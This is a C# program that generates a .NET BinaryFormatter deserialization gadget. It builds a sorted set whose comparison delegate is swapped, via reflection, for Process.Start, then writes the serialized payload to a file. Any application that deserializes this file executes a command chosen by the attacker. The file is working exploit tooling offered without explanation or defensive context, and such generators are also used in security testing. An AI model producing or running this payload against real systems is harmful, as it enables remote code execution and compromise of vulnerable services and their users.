using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen5 {
    static void Main(string[] args) {
        string fileName = args[0];    // must sort FIRST ordinal
        string arguments = args[1];   // must sort SECOND ordinal
        string outFile = args[2];
        if (string.CompareOrdinal(fileName, arguments) >= 0)
            throw new Exception("ORDER BROKEN: fileName must sort before arguments");
        var d = new Comparison<string>((a, b) => string.CompareOrdinal(a, b));
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add(fileName);
        set.Add(arguments);
        var fi = typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic | BindingFlags.Instance);
        fi.SetValue(d, new Delegate[] { new Func<string, string, Process>(Process.Start) });
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) { bf.Serialize(ms, set); File.WriteAllBytes(outFile, ms.ToArray()); }
        Console.WriteLine("[+] " + outFile + " (" + new FileInfo(outFile).Length + " bytes)");
    }
}
